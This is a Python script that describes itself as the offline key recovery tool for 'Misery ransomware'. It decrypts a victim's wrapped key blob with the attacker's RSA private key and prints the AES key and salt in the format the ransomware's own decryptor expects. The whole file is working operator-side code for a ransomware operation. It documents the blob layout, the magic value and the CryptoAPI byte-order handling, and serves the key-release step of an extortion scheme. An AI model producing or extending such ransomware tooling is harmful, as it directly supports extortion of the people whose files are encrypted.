#!/usr/bin/env python3
"""
Offline key recovery tool for Misery ransomware.

Decrypts a victim's misery.key.enc blob using the attacker's RSA private key.
Outputs the salt and AES key in the same hex format the GUI decryptor expects.

Usage: python3 unwrap.py private.pem misery.key.enc
"""

import sys
import struct

try:
    from cryptography.hazmat.primitives.asymmetric import padding
    from cryptography.hazmat.primitives import hashes, serialization
except ImportError:
    print("Install: pip install cryptography", file=sys.stderr)
    sys.exit(1)


BLOB_MAGIC = 0x5952534D  # "MSRY" as stored by C on little-endian
SALT_SIZE = 16
WRAPPED_KEY_SIZE = 256
BLOB_SIZE = 4 + SALT_SIZE + WRAPPED_KEY_SIZE  # 276 bytes


def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <private.pem> <misery.key.enc>")
        sys.exit(1)

    priv_path = sys.argv[1]
    blob_path = sys.argv[2]

    with open(priv_path, 'rb') as f:
        private_key = serialization.load_pem_private_key(f.read(), password=None)

    with open(blob_path, 'rb') as f:
        data = f.read()

    if len(data) != BLOB_SIZE:
        print(f"ERROR: Expected {BLOB_SIZE} bytes, got {len(data)}", file=sys.stderr)
        sys.exit(1)

    magic = struct.unpack_from('<I', data, 0)[0]
    if magic != BLOB_MAGIC:
        print(f"ERROR: Bad magic 0x{magic:08X} (expected 0x{BLOB_MAGIC:08X})",
              file=sys.stderr)
        sys.exit(1)

    salt = data[4:4 + SALT_SIZE]
    wrapped_key = data[4 + SALT_SIZE:4 + SALT_SIZE + WRAPPED_KEY_SIZE]

    # CryptoAPI CryptEncrypt with CRYPT_OAEP produces a little-endian ciphertext
    wrapped_key_be = bytes(reversed(wrapped_key))

    aes_key = private_key.decrypt(
        wrapped_key_be,
        padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA1()),
            algorithm=hashes.SHA1(),
            label=None
        )
    )

    salt_hex = salt.hex()
    key_hex = aes_key.hex()

    print(f"Salt: {salt_hex}")
    print(f"Key:  {key_hex}")
    print()
    print("For GUI decryptor, enter this 64-char key:")
    print(key_hex)
    print()
    print("For misery.key format (paste into file):")
    print(salt_hex)
    print(key_hex)


if __name__ == '__main__':
    main()
